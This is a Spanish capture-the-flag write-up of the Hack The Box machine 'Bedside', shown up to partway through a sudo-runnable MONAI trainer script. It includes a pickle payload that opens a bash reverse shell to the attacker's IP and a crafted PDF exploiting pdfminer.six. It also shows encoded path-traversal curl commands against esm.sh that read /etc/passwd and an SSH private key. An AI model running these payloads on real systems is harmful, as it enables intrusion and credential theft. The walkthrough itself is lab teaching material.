---
title: "HTB Machine: Bedside"
date: 2026-12-07T11:40:00+01:00
description: "Writeup de Bedside, una Linux Medium de Hack The Box: deserialización insegura en pdfminer.six (CVE-2025-64512), path traversal en esm.sh (CVE-2026-102657) y un checkpoint de MONAI cargado con sudo (CVE-2025-58756)."
tags: ["HTB", "Linux", "Docker", "pdfminer.six", "esm.sh", "MONAI", "PyTorch", "Insecure Deserialization", "Path Traversal", "Sudo Abuse", "CVE-2025-64512", "CVE-2026-102657", "CVE-2025-58756"]
toc: true
draft: false
---

| **Máquina** | **Dificultad** | **#** |
|---|---|---|
| Bedside | Medium | • **CVE:** `CVE-2025-64512` `CVE-2026-102657` `CVE-2025-58756`<br>• **TECHNOLOGIES:** `Apache` `PHP` `pdfminer.six` `Docker` `esm.sh` `SSH` `MONAI` `PyTorch`<br>• **TOOLS:** `nmap` `whatweb` `curl` `ffuf` `feroxbuster` `Burp Suite` `netcat` `ssh` `uv`<br>• **TECHNIQUES & ATTACKS:** `Virtual Host Fuzzing` `Insecure Deserialization` `Path Traversal` `Sudo Abuse` |

Esta semana tenemos Bedside, una máquina bastante interesante que explota varios CVE de su stack. Al parecer simula una clínica que está implementando IA en sus procesos, con un portal de investigación al que el personal sube imágenes y PDF para entrenar modelos. Los CVE son bastante recientes y tienen prueba de concepto publicada en el aviso de cada proyecto. Casi todo el trabajo consiste en reconocer qué hay detrás de cada servicio y en qué versión, y la propia máquina va dando pistas en cabeceras, mensajes de error y ficheros que deja a la vista. Tal vez lo más interesante de la máquina sea la enumeración dentro de un contenedor de Docker, porque todo lo que hace falta saber (qué carpetas comparte con el host y qué puertos hay detrás) sale de leer `/proc` a mano.

## Reconocimiento

### Escaneo de puertos

Para el escaneo tiro de `nmap` contra los dos puertos que tiene abiertos la máquina, el `22` y el `80`. Con `-sCV` lanza los scripts por defecto y saca las versiones de lo que escucha, con `-Pn` se salta la comprobación de si el host responde (que ya sé que sí) y con `-oN` me guarda la salida en un fichero para tenerla a mano.

```bash
nmap -sCV -p22,80 -Pn -oN 10.129.248.191_TCPScan 10.129.248.191
```

![](image-20261206-131208.png)

Lo que sale son dos puertos y poco más, un **OpenSSH** `10.0p2` en el `22` y un **Apache** `2.4.68` en el `80`. Por el paquete del SSH (`7+deb13u4`) lo que hay debajo es un Debian 13, y el script `http-title` se queja de que no ha seguido una redirección a `http://bedside.htb/`, con lo que ya tengo el primer nombre para el `/etc/hosts` sin haber abierto el navegador.

## Enumeración web

### bedside.htb: HTTP - 80/ TCP

Con el nombre ya en el `/etc/hosts` le paso un `whatweb`, a ver qué tecnologías canta la web, y pido solo las cabeceras con `curl -I`, primero por nombre y luego por IP (que la llevo guardada en la variable `$target`).

```bash
whatweb http://bedside.htb
curl -I http://bedside.htb
curl -I http://$target
```

![](image-20261206-131846.png)

Por nombre devuelve su `200` y por IP contesta con un `301` hacia `http://bedside.htb/`, porque el Apache reparte por nombre y lo que no reconoce lo manda al dominio principal. `whatweb` aporta más bien poco, el título `Bedside Clinic` y un correo de contacto, `contact@bedside.htb`.

![](image-20261206-131525.png)

La web es la página corporativa de una clínica de cardiología que presume de tratar corazones con IA, con sus secciones `About Us`, `Treatments`, `AI Innovations` y `Contact`.

Con un dominio de por medio toca buscar más **virtual hosts**, y para eso tiro de `ffuf`, que lanza todas las peticiones contra la IP cambiando solo la cabecera `Host` (cada palabra de la lista va donde pone `FUZZ`). Con `-ac` calibra él solo el filtro que descarta la respuesta por defecto del servidor, que si no me sale la lista entera con su `301`.

```bash
ffuf -ac -u http://10.129.248.191/ -H "Host: FUZZ.bedside.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

![](image-20261206-131441.png)

Solo sale uno, `research`, con un `200` y `3152` bytes de respuesta, y lo añado al `/etc/hosts` junto al dominio principal.

![](image-20261206-131424.png)

Antes de cambiar de sitio le paso un `feroxbuster` a `bedside.htb`, con la URL en `-u` y `-x php jpg` para que pruebe también cada palabra con esas dos extensiones, no vaya a ser que me deje algo sin mirar.

```bash
feroxbuster -u http://bedside.htb -x php jpg
```

![](image-20261206-135124.png)

Y no, la web entera es un `index.php` y el jQuery que cuelga de `/javascript`, así que por aquí no hay nada que rascar.

### research.bedside.htb: HTTP - 80/ TCP

![](image-20261206-133116.png)

`research.bedside.htb` ya tiene más chicha, porque sirve el `Bedside Research Portal`, un **portal de subida de ficheros** para que el personal mande radiografías, TAC y documentos de investigación con los que entrenar modelos de IA. El aviso dice que solo acepta `jpeg`, `jpg`, `png`, `bmp`, `tiff`, `dcm` y `pdf`, que las colecciones se pueden subir como archivos comprimidos y, en la letra pequeña del formulario, que ciertos formatos se convierten a un formato estándar antes de usarse en el entrenamiento. Esas dos últimas me las apunto, porque los comprimidos y las conversiones automáticas es donde se suelen romper estas cosas.

![](image-20261206-133155.png)

![](image-20261206-133231.png)

Antes de intentar nada raro subo una imagen cualquiera para ver cómo se comporta con algo legítimo, y la acepta con un `File uploaded successfully: images.png`. En Burp la petición es un `POST` a la raíz con el fichero en el campo `uploadFile` de un `multipart/form-data`, sin cookies ni tokens de por medio.

![](image-20261206-134436.png)

![](image-20261206-134609.png)

Un formulario de subida en un servidor con PHP pide a gritos una webshell, así que le mando la `php-reverse-shell.php` de pentestmonkey tal cual, por si cuela. No cuela, pero el error es bastante más generoso que el cartel de la portada y enumera las extensiones que admite de verdad, `jpeg, jpg, png, bmp, tiff, dcm, pdf, gz, zip`. El `gz` y el `zip` no estaban en el cartel, y son los "archivos comprimidos" de antes con nombre y apellidos.

![](image-20261206-135051.png)

Bueno, pues pruebo a disfrazarla y en el Repeater le cambio la extensión a `.png` y el `Content-Type` a `image/png`, que tampoco cuela. El mensaje ahora es `MIME type mismatch. Unable to upload file to destination /var/www/research.bedside.htb/uploads`, y eso quiere decir que el servidor mira que el contenido cuadre con la extensión y no se fía de lo que yo le diga. Me quedo sin webshell, pero el error me regala **la ruta absoluta** del directorio de subidas.

Me falta saber dónde acaban los ficheros que el portal sí acepta, así que le paso el mismo `feroxbuster` al subdominio.

```bash
feroxbuster -u http://research.bedside.htb -x php jpg
```

![](image-20261206-135406.png)

![](image-20261206-135458.png)

Encuentra un `/uploads/`, y ahí sigue la imagen del principio, `http://research.bedside.htb/uploads/images.png`, con el mismo nombre con el que la subí. Los ficheros **se guardan sin renombrar**, por lo que se ve, y en una ruta que ya conozco de principio a fin.

Y antes de dar el reconocimiento por terminado le paso también el `whatweb` al subdominio, que al principal ya se lo había pasado.

```bash
whatweb http://research.bedside.htb
```

![](image-20261206-135827.png)

![](image-20261206-140010.png)

Aquí sí canta algo, una cabecera `X-Powered-By: pdfminer.six` (en Burp se ve igual), que ya son ganas de dar pistas. [pdfminer.six](https://github.com/pdfminer/pdfminer.six) es una librería de Python para extraer el texto de documentos PDF, y encaja con la conversión de formatos que anunciaba la letra pequeña, así que lo lógico es que los PDF que se suben acaben pasando por ella.

## Shell como datawrangler en el contenedor

### Explotación de CVE-2025-64512

![](image-20261206-140429.png)

Con el nombre de la librería en la mano le pregunto a Google por sus vulnerabilidades y sale la [CVE-2025-64512](https://nvd.nist.gov/vuln/detail/CVE-2025-64512), parcheada en la versión `20251107`, y de propina la CVE-2025-70559, que cierra en la `20251230` lo que ese primer arreglo dejó a medias. Qué versión hay instalada todavía no lo sé, así que tiro adelante con que es vulnerable y lo apunto como supuesto.

Según el [advisory del proyecto](https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp), pdfminer.six guarda sus **CMap** (las tablas de correspondencia de caracteres que usan las fuentes de un PDF) en ficheros `.pickle.gz`, y `CMapDB._load_data()` los carga con `pickle.loads()`. El nombre del CMap lo pone el propio PDF en el campo `/Encoding` de la fuente. La función se limita a quitarle los bytes nulos, añadirle `.pickle.gz` y unirlo al directorio de CMaps con `os.path.join`, que descarta todo lo anterior en cuanto un componente es una ruta absoluta.

El caso es que con un `/Encoding` absoluto el PDF consigue que pdfminer deserialice cualquier `.pickle.gz` del disco, y [deserializar un pickle ajeno](https://docs.python.org/3/library/pickle.html) equivale a ejecutar el código que lleve dentro. En Linux hace falta además poder dejar ese fichero en una ruta conocida del servidor. El portal admite `gz`, guarda las subidas con su nombre original y el error del `MIME type mismatch` ya me dio la ruta, o sea que las tres condiciones las cumple él solito.

El advisory trae una prueba de concepto con dos piezas, un script que genera el pickle y un PDF que apunta a él. Del script solo toco el código que se ejecuta al deserializar, que pasa a ser una reverse shell contra mi `10.10.17.14` por el `443`. De paso cambio el `eval` de la prueba de concepto por `exec`, porque `eval` solo admite expresiones y mi código empieza por un `import`. La shell va dentro de un `bash -c` porque `os.system` lanza el comando con `sh`, y lo de `/dev/tcp` es cosa de bash.

```python
#!/usr/bin/env python3
import pickle
import gzip

def create_demo_pickle():
    print("Creating demonstration pickle file...")

    class EvilPayload:
        def __reduce__(self):
            code = '''import os; os.system("bash -c 'bash -i >& /dev/tcp/10.10.17.14/443 0>&1'")'''
            return (exec, (code,))

    demo_cmap_data = EvilPayload()

    target_path = "./malicious.pickle.gz"

    try:
        with gzip.open(target_path, 'wb') as f:
            pickle.dump(demo_cmap_data, f)
        print(f"✓ Created demonstration pickle file: {target_path}")
        return target_path

    except Exception as e:
        print(f"✗ Error creating pickle file: {e}")
        return None

if __name__ == "__main__":
    create_demo_pickle()
```

Lo ejecuto con `python3` y me deja el `malicious.pickle.gz` en el directorio de trabajo.

```bash
python3 CVE-2025-64512.py
```

El PDF es el de la prueba de concepto con una sola línea cambiada, el `/Encoding` de la fuente, que pasa a valer `/#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious`. En un nombre de PDF `#2F` es la barra codificada en hexadecimal, y lo que le estoy diciendo con eso es `/var/www/research.bedside.htb/uploads/malicious`, la ruta que me regaló el error (el `.pickle.gz` del final ya se lo pone pdfminer). Lo creo con un `cat` y un heredoc para no pelearme con ningún editor.

```bash
cat > malicious.pdf << 'EOF'
%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj

2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj

3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj

4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj

5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious
/DescendantFonts [6 0 R]
>>
endobj

6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj

7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj

xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF
EOF
```

Dejo un `nc` escuchando en el `443` y subo los dos ficheros por el portal, primero el `malicious.pickle.gz` y después el `malicious.pdf`, para que cuando alguien abra el PDF el pickle ya esté esperándolo.

```bash
nc -lnvp 443
```

![](image-20261206-170822.png)

![](image-20261206-170908.png)

El portal acepta sin rechistar un fichero que se llama `malicious.pdf`, y al poco entra la conexión. Tengo shell como `datawrangler` en un equipo que se llama `data-wrangler`, dentro de `/app`.

## Enumeración local del contenedor

Ya con shell lo primero es saber dónde he caído, así que me voy a la raíz y tiro un `ls -la`.

```bash
cd /
ls -la
```

![](image-20261206-171118.png)

El `.dockerenv` confirma lo que el nombre del equipo ya dejaba intuir, que estoy dentro de un **contenedor Docker**, con el host todavía por alcanzar. En la raíz hay además un `/datastore` que es de `datawrangler` y del grupo `dataops`, con permisos `drwxrwx---`, y es lo único de todo el listado que no pertenece a `root`.

### Ficheros de la aplicación

Vuelvo a `/app`, que es donde aterrizó la shell, a ver qué hay.

```bash
cd /app
ls -la
```

![](image-20261206-171607.png)

Solo hay dos ficheros, `requirements.txt` y `pdf_watcher.py`, y empiezo por el primero, que es el que me puede decir qué versión de pdfminer.six hay instalada.

```bash
cat requirements.txt
```

```text
pdfminer.six==20250506
```

El `requirements.txt` fija la `20250506`, de mayo de 2025 y seis meses anterior al primer parche. Supuesto cerrado.

El otro me lo leo entero, porque por el nombre tiene toda la pinta de ser el que procesó mi PDF.

```bash
cat pdf_watcher.py
```

```python
import subprocess
import glob
import os
import time
import sys
import uuid
import stat
from pathlib import Path

# Container paths
#UPLOAD_DIR = "/var/www/html/uploads"
UPLOAD_DIR = "/var/www/research.bedside.htb/uploads"
OUTPUT_DIR = "/datastore/staging"

TIMEOUT = 10
SLEEP_INTERVAL = 30

os.makedirs(OUTPUT_DIR, exist_ok=True)

def is_suspicious_filename(name: str) -> bool:
    if name.startswith("/") or ".." in name or name.startswith("-"):
        return True
    if any(ord(ch) < 32 for ch in name):
        return True
    return False

def process_pdf(pdf_path, randomized_name):
    filename = os.path.basename(pdf_path)

    reason = None

    # Basic filename check
    if is_suspicious_filename(filename):
        reason = "suspicious filename"
    # Reject symlinks
    else:
        st = os.lstat(pdf_path)
        if stat.S_ISLNK(st.st_mode):
            reason = "symlink"
        # Reject non-regular files
        elif not stat.S_ISREG(st.st_mode):
            reason = "non-regular file"

    if reason:
        print(f"[DEBUG] Skipping {filename}: {reason}")
        return

    output_file = os.path.join(OUTPUT_DIR, f"{randomized_name}.txt")

    try:
        subprocess.run(
            ["pdf2txt.py", pdf_path, "-o", output_file],
            timeout=TIMEOUT,
            check=True
        )
        print(f"Processed: {pdf_path} -> {output_file}")
    except subprocess.TimeoutExpired:
        print(f"Timeout expired for {pdf_path}, skipping...")
    except subprocess.CalledProcessError as e:
        print(f"Error processing {pdf_path}: {e}")
    except Exception as e:
        print(f"Unexpected error processing {pdf_path}: {e}")

def main():
    while True:
        pdf_files = glob.glob(os.path.join(UPLOAD_DIR, "*.pdf"))
        if not pdf_files:
            print("No PDF files found.")
            time.sleep(SLEEP_INTERVAL)
            continue

        for pdf_path in pdf_files:
            randomized_name = str(uuid.uuid4())
            process_pdf(pdf_path, randomized_name)

        time.sleep(SLEEP_INTERVAL)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("Shutting down...")
        sys.exit(0)
```

Y lo es, un bucle que cada 30 segundos recorre los `.pdf` de `/var/www/research.bedside.htb/uploads` y le pasa cada uno a `pdf2txt.py` (la utilidad de línea de comandos de pdfminer.six), con 10 segundos de timeout y la salida en `/datastore/staging`. Antes de eso se toma la molestia de comprobar que el nombre no lleve cosas raras y que sea un fichero regular y no un enlace, y del contenido, que era lo único que importaba, no mira nada.

### Directorios compartidos con el host

El script lee de `/var/www/research.bedside.htb/uploads`, la misma ruta que me dio el error del portal, y eso solo puede ser porque el directorio de subidas existe también aquí dentro, así que me acerco a mirarlo.

```bash
cd /var/www/research.bedside.htb/uploads
ls -la
```

![](image-20261206-171917.png)

Y ahí siguen mis tres subidas, a nombre de `www-data`, el usuario con el que las escribió el Apache del portal. Eso huele a carpeta compartida, y de dónde sale me lo dice `/proc/mounts`, donde filtro por `uploads` y de paso por `datastore`.

```bash
cat /proc/mounts | grep -i -e uploads -e datastore
```

![](image-20261206-172019.png)

Los dos cuelgan de `/dev/sda4`, el disco del host, montados en lectura y escritura. Son [**bind mounts**](https://docs.docker.com/engine/storage/bind-mounts/), o sea carpetas del host compartidas tal cual con el contenedor, y lo que yo escriba en ellas desde aquí aparece al otro lado, cosa que me apunto sobre todo por el `/datastore`.

### Puertos en escucha

Lo siguiente es ver qué hay escuchando, y para no depender de que haya `ss` o `netstat` leo la tabla de sockets del kernel directamente de [`/proc/net/tcp`](https://www.kernel.org/doc/html/latest/networking/proc_net_tcp.html).

```bash
cat /proc/net/tcp
```

![](image-20261206-172042.png)

El formato es una fantasía, con las direcciones en hexadecimal y los bytes al revés, y el estado `0A` es `LISTEN`. La última línea es mi propia reverse shell, y su dirección local, `BFF8810A`, leída de atrás adelante es la `10.129.248.191`, la IP de la máquina. Un contenedor con red propia tendría ahí una IP interna de Docker, y que salga la de la máquina quiere decir que este [**comparte la pila de red del host**](https://docs.docker.com/engine/network/drivers/host/) y que los puertos que estoy viendo son los del host, que para aislar algo es una forma curiosa de montarlo.

Como paso de traducir hexadecimal a ojo, monto un churro de shell que recorre `/proc/net/tcp` y `/proc/net/tcp6`, se queda con los sockets en `LISTEN` y me convierte dirección y puerto con `printf`.

```bash
cat /proc/net/tcp /proc/net/tcp6 | while read -r _ laddr _ st _; do [ "$st" = 0A ] && printf '%x:%d\n' "0x${laddr%%:*}" "0x${laddr##*:}"; done | sort -u
```

![](image-20261206-172128.png)

Además del `22` y el `80` que ya conocía aparecen un `36789` atado a `127.0.0.1` y un `3000` que desde fuera no salía. Empiezo por el `3000` y le pido la raíz con `curl`, a ver qué contesta.

```bash
curl localhost:3000
```

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Bedside Clinic - Image Viewer</title>
  <style>
    body {
      font-family: 'Segoe UI', sans-serif;
      background-color: #f4f9fc;
      color: #0b3d91;
      margin: 0;
      padding: 20px;
    }

    h1 {
      text-align: center;
      color: #0b3d91;
    }

    #root {
      display: flex;
      flex-direction: column;
      align-items: center;
    }

    .viewer {
      display: flex;
      flex-direction: column;
      align-items: center;
      margin-top: 20px;
    }

    .mask-grid {
      display: grid;
      grid-template-columns: repeat(5, 40px);
      gap: 2px;
      margin-top: 10px;
    }

    .cell {
      width: 40px;
      height: 40px;
      display: flex;
      justify-content: center;
      align-items: center;
      font-weight: bold;
      border-radius: 4px;
      color: #ffffff;
    }

    .cell-0 { background-color: #a0c4ff; }
    .cell-1 { background-color: #0077b6; }

    .controls {
      margin-top: 15px;
      display: flex;
      gap: 10px;
      align-items: center;
    }

    .controls button {
      padding: 6px 12px;
      font-size: 14px;
      border-radius: 4px;
      border: none;
      background-color: #0b3d91;
      color: white;
      cursor: pointer;
    }

    .controls button:disabled {
      background-color: #a0c4ff;
      cursor: not-allowed;
    }
  </style>
</head>
<body>
  <h1>Bedside Clinic - Image Viewer</h1>
  <div id="root"></div>

  <script type="module">
  	import React from './vendor/react.js';
  	import ReactDOM from './vendor/react-dom.js';
  	import _ from './vendor/lodash.js';

    // Simulate fetching multi-slice MRI + mask data
    async function fetchSlices() {
      // For demo: generate 5 slices with random masks
      const slices = [];
      for (let i = 0; i < 5; i++) {
        const mask = Array.from({ length: 5 }, () =>
          Array.from({ length: 5 }, () => Math.round(Math.random()))
        );
        slices.push({ id: `slice_${i+1}`, mask });
      }
      return slices;
    }

    function MaskGrid({ mask }) {
      return (
        <div className="mask-grid">
          {mask.flat().map((cell, idx) => (
            <div key={idx} className={`cell cell-${cell}`}>{cell}</div>
          ))}
        </div>
      );
    }

    function Viewer({ slices }) {
      const [currentIndex, setCurrentIndex] = React.useState(0);
      const slice = slices[currentIndex];

      const prevSlice = () => setCurrentIndex(idx => Math.max(0, idx - 1));
      const nextSlice = () => setCurrentIndex(idx => Math.min(slices.length - 1, idx + 1));

      return (
        <div className="viewer">
          <h2>{slice.id}</h2>
          <MaskGrid mask={slice.mask} />
          <div className="controls">
            <button onClick={prevSlice} disabled={currentIndex === 0}>Previous Slice</button>
            <span>Slice {currentIndex + 1} / {slices.length}</span>
            <button onClick={nextSlice} disabled={currentIndex === slices.length - 1}>Next Slice</button>
          </div>
        </div>
      );
    }

    function App() {
      const [slices, setSlices] = React.useState([]);

      React.useEffect(() => {
        fetchSlices().then(setSlices);
      }, []);

      return slices.length > 0 ? <Viewer slices={slices} /> : <p>Loading slices...</p>;
    }

    ReactDOM.render(<App />, document.getElementById('root'));
  </script>
</body>
</html>
<script type="module">import createHotContext from"/@hmr";const hot=createHotContext("/index.html");hot.watch(()=>location.reload());</script><script>console.log("%c💚 Built with esm.sh/x, please uncheck \"Disable cache\" in Network tab for better DX!", "color:green")</script>datawrangler@data-wrangler:/var/www/research.bedside.htb/uploads$ 
```

Contesta una aplicación web, `Bedside Clinic - Image Viewer`, un visor de cortes de resonancia hecho con React que de momento se dedica a pintar máscaras aleatorias (lo dice el propio código, `For demo`). Al final de la respuesta el servidor añade por su cuenta un script de recarga en caliente y un `console.log` que dice `Built with esm.sh/x`, señal de que alguien dejó un servidor de desarrollo escuchando. [esm.sh](https://github.com/esm-dev/esm.sh) es una CDN para desarrollo web sin paso de compilación, y su repositorio incluye un servidor de ficheros estáticos, que es lo que tiene toda la pinta de estar detrás del `3000`.

## Shell como developer en bedside

### Explotación de CVE-2026-102657

Misma jugada que con pdfminer, busco el nombre y resulta que ese servidor de ficheros (`web.NewHandler`) tiene publicada desde el 6 de noviembre de 2026 la [CVE-2026-102657](https://nvd.nist.gov/vuln/detail/CVE-2026-102657), un **path traversal**. Según el [advisory](https://github.com/advisories/GHSA-g3c2-rjq2-c763), el manejador une la ruta de la petición con el directorio de la aplicación mediante `filepath.Join` y no comprueba que el resultado siga dentro de él. Un `/../` de toda la vida no llega, porque el `ServeMux` de Go lo redirige antes, pero los segmentos codificados como `%2e%2e` se decodifican en `r.URL.Path` y se saltan esa redirección. Con eso se lee, sin autenticarse, cualquier fichero al que llegue el usuario del proceso, y hasta ahí llega, porque el aviso no confirma ni escritura ni ejecución de código.

Para probarlo pido el `/etc/passwd` subiendo cuatro niveles, que no sé a qué profundidad está la aplicación y de la raíz no se puede pasar. El [`--path-as-is`](https://curl.se/docs/manpage.html#--path-as-is) le dice a `curl` que mande la ruta tal cual, sin ponerse él a resolver los `..` antes de enviarla.

```bash
curl --path-as-is 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
```

![](image-20261206-172502.png)

Y lo devuelve enterito, con dos cuentas con shell además de `root`, que son `developer` (uid `1000`) y `datawrangler`, la del uid `988`, el mismo que figuraba en la columna `uid` de mi conexión en `/proc/net/tcp`.

Antes de ponerme a pedir ficheros a lo loco quiero saber con qué usuario estoy leyendo, y para eso pido `/proc/self/environ`, las variables de entorno del proceso que atiende la petición. Van separadas por bytes nulos, así que el `tr` me los convierte en saltos de línea.

```bash
curl --path-as-is -s 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/proc/self/environ' -o- | tr '\0' '\n'
```

![](image-20261206-172644.png)

El proceso corre como `developer`, con su home en `/home/developer`, y la ruta de cgroup de [`MEMORY_PRESSURE_WATCH`](https://systemd.io/PRESSURE/) nombra un `esm.service`. Eso es un servicio de systemd, así que el servidor del `3000` **vive en el host** y lo que estoy leyendo desde el contenedor son los ficheros del host.

### Clave privada de SSH

Con un usuario con home y el `22` abierto, lo primero que pido es su clave privada de SSH, por si suena la flauta.

```bash
curl --path-as-is -s 'http://127.0.0.1:3000/%2e%2e/%2e%2e/%2e%2e/%2e%2e/home/developer/.ssh/id_rsa' 
```

![](image-20261206-172831.png)

Y suena, porque en `/home/developer/.ssh/id_rsa` hay una clave OpenSSH, que guardo como `bedside-developer.key` y con la que entro por SSH.

```bash
ssh -i bedside-developer.key developer@bedside.htb
```

![](image-20261206-173108.png)

El prompt ya es `developer@bedside`, sobre un Debian 13 con kernel `6.12.95`, de modo que he salido del contenedor sin tocar Docker y **estoy en el host**.

## Enumeración local de bedside

Ya como `developer` toca la ronda de siempre, empezando por lo que me dejan hacer con `sudo`.

```bash
sudo -l
```

![](image-20261206-173253.png)

`developer` puede lanzar como cualquier usuario y sin contraseña un único comando, `/usr/bin/python3 /opt/trainer/bedside_trainer.py`, y cuando `sudo` te deja un script concreto lo que toca es leérselo entero.

```bash
cat /opt/trainer/bedside_trainer.py
```

```python
#!/usr/bin/env python3
"""
Bedside Clinic - MONAI trainer (v0.1.0-beta)

This software is an internal beta release intended for use by company staff and developers
for testing, experimentation, and development purposes only.

Key points:

- Staff must **exercise caution** and ensure proper backups of any data used with this tool.
- This tool should **not be used for clinical decision-making** or in patient care.
- Further development, testing, and validation are required before any production deployment.

Usage:
    python bedside_trainer.py [--epochs N] [--batch-size N] [--lr LR] [--scanner /dev/usbscanner0]

Notes:
- Root access is required if specifying a hardware scanner.
- RAW_DIR is currently a placeholder for future integration. Preprocessing features will be added in the future to handle more complex files (DICOM, NIfTI, etc.)
- Current data flow is as follows: [staging/] > [processed/] > (DataLoader) > model
- Script is currently fully functional with image files (jpeg, png, etc.). Refer to allowed extensions for supported types.

"""

import os
import sys
import shutil
import argparse
from pathlib import Path
from datetime import datetime
import logging
import warnings
import torch
import torch.nn as nn
import torch.optim as optim
from torch.utils.tensorboard import SummaryWriter
from torch.utils.data import DataLoader

# MONAI imports
warnings.filterwarnings("ignore", category=FutureWarning)
from monai.data import Dataset, CacheDataset
from monai.transforms import (
    Compose, LoadImaged, EnsureChannelFirstd, ScaleIntensityd,
    RandSpatialCropd, ToTensord, EnsureTyped, ResizeWithPadOrCropd
)
from monai.handlers import CheckpointLoader  # <-- Correct import

# --------------------------                              
# Datastore paths
# --------------------------                              
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"

for d in (CHECKPOINT_DIR, LOGS_DIR, MODELS_DIR, PROCESSED_DIR, RAW_DIR, STAGING_DIR):
    d.mkdir(parents=True, exist_ok=True)

# --------------------------
# Logging setup
# --------------------------
log_file = LOGS_DIR / f"training_{datetime.now().strftime('%Y%m%d-%H%M%S')}.log"
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger(__name__)

# --------------------------
# File types
# --------------------------
ALLOWED_EXTS = {
    "jpeg", "jpg", "png", "bmp", "tiff", "tif",
    "gif", "dcm", "ima", "mhd", "raw", "nrrd",
    "nii", "gz", "hdr", "img", "zip", "tar", "tar.gz", "7z",
    "pdf", "txt", "npy"
}

# --------------------------
# Device
# --------------------------
DEVICE = torch.device("cuda" if torch.cuda.is_available() else "cpu")

# --------------------------
# Utility functions
# --------------------------
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None

def is_nifti(p: Path):
    return p.suffix in (".nii", ".gz") and (p.name.endswith(".nii") or p.name.endswith(".nii.gz"))

def collect_processed_files(processed_dir: Path, limit=None):
    files = [p for p in processed_dir.glob("**/*") if p.is_file() and p.suffix.lower().lstrip(".") in ALLOWED_EXTS]
    if limit:
        files = files[:limit]
    return [{"image": str(p)} for p in files]

def conservative_promote_from_staging(staging_dir: Path, processed_dir: Path, max_files=100):
    promoted = 0
    for p in sorted(staging_dir.iterdir()):
        if promoted >= max_files:
            break
        if not p.is_file():
            continue
        ext = p.suffix.lower().lstrip(".")
        if ext in ALLOWED_EXTS:
            dest = processed_dir / p.name
            try:
                shutil.move(str(p), str(dest))
                promoted += 1
            except Exception as e:
                logger.warning(f"Failed to promote {p}: {e}")
    return promoted

def prepare_dataloader_from_processed(processed_dir: Path, batch_size: int):
    data = collect_processed_files(processed_dir)
    if not data:
        return None, 0

    contains_nifti = any(is_nifti(Path(d["image"])) for d in data)

    if contains_nifti:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            RandSpatialCropd(keys=["image"], roi_size=(64,64,64), random_size=False),
            EnsureTyped(keys=["image"])
        ])
        dataset = CacheDataset(data=data, transform=transforms, cache_rate=1.0, num_workers=1)
    else:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            ResizeWithPadOrCropd(keys=["image"], spatial_size=(64,64)),
            ToTensord(keys=["image"]),
            EnsureTyped(keys=["image"])
        ])
        dataset = Dataset(data=data, transform=transforms)

    dataloader = DataLoader(dataset, batch_size=batch_size, shuffle=True, num_workers=1)
    return dataloader, len(data)

def build_model(dataloader=None, hidden_dim=128):
    if dataloader is None:
        raise ValueError("Dataloader must be provided to infer input size.")
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
    n_features = sample_batch.numel() // sample_batch.shape[0]
    logger.info(f"Auto-detected input features: {n_features}")
    model = nn.Sequential(
        nn.Flatten(),
        nn.Linear(n_features, hidden_dim),
        nn.ReLU(),
        nn.Linear(hidden_dim, 1)
    )
    return model

# --------------------------
# Main
# --------------------------
def main():
    parser = argparse.ArgumentParser(description="MONAI trainer with datastore integration")
    parser.add_argument("--epochs", "-e", type=int, default=50, help="Number of training epochs")
    parser.add_argument("--batch-size", "-b", type=int, default=4, help="Batch size")
    parser.add_argument("--lr", type=float, default=1e-3, help="Learning rate")
    parser.add_argument("--scanner", type=str, default=None, help="Hardware scanner device (requires root)")
    args = parser.parse_args()

    if args.scanner and os.geteuid() != 0:
        logger.error("Root access required to use a hardware scanner. Exiting.")
        sys.exit(1)

    NUM_EPOCHS = args.epochs
    BATCH_SIZE = args.batch_size
    LEARNING_RATE = args.lr
    SAVE_INTERVAL = 5

